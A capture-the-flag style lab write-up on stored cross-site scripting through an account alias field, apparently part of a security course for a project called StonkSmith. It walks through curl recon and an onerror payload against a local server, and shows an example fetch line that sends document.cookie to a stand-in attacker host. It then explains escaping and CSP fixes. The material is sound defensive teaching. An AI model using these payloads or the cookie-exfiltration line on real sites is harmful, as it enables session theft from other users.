# 4. Alias Attack: stored XSS

**Class:** CWE-79, cross-site scripting (stored) ·
**Endpoints:** `POST /alias`, `GET /brief`, `POST /brief/report`

## Recon

Accounts can be renamed, and the brief lists them under their alias. Try a tag
that does no harm:

```bash
curl -s -b jar -d 'account_id=1&alias=<b>bold</b>' http://127.0.0.1:8765/alias
curl -s -b jar -D - http://127.0.0.1:8765/brief
```

The `<b>` comes back as markup, not as `&lt;b&gt;`, and the response has no
`Content-Security-Policy` header. That means the alias is injected straight into
the page, and nothing stops a script from running.

## Exploit

`<script>` works, but an event handler is the classic payload because it also
works inside `innerHTML`, where `<script>` elements don't run:

```bash
curl -s -b jar --data-urlencode 'account_id=1' \
  --data-urlencode 'alias=<img src=x onerror=alert(document.cookie)>' \
  http://127.0.0.1:8765/alias
curl -s -b jar -X POST http://127.0.0.1:8765/brief/report
# The admin's browser ran script from your brief ... admin_session=SSLAB{xss-…}
```

It's stored XSS because the payload is saved and then served to someone else.
Here that's the admin who reviews your brief, and their session is what the
script can reach. In a real browser, a payload like
`fetch('https://attacker.invalid/?c='+document.cookie)` would carry it out. An
`HttpOnly` cookie would block that particular theft, but the script can still do
anything the admin can do on the page.

## Root cause

```python
items = "".join(f"<li>{alias}: ${value:,.2f}</li>" for alias, value in rows)
```

Text from a user is joined into HTML without escaping, and the page sends no CSP
that would limit what the injected markup can do.

## Fix

There are two layers, and the patched lab uses both:

1. **Escape on output.** `html.escape(alias)` turns `<` into `&lt;`, so the
   alias is shown as text. This is the actual fix.
2. **A Content-Security-Policy** of `default-src 'none'; style-src
   'unsafe-inline'`. With no `script-src`, no script runs at all, including
   inline handlers. This is defence in depth: it catches the escape someone
   forgets to write next year.

## In the real StonkSmith

The morning brief is an HTML file built from text scraped from broker sites,
which is attacker-controlled in the same way. Every scraped string goes through
`html.escape` in [`etc/brief_html.py`](../../src/stonksmith/etc/brief_html.py),
and the page carries a CSP in a `<meta>` tag that allows no script.
[`test_brief_escapes_scraped_text.py`](../../tests/test_brief_escapes_scraped_text.py)
holds the escaping, and
[`test_brief_runs_nothing_even_unescaped.py`](../../tests/test_brief_runs_nothing_even_unescaped.py)
holds the CSP on its own: it feeds an unescaped payload through and asserts that
the policy still blocks it. The design is in the
[threat model](../../docs/threat-model.md).
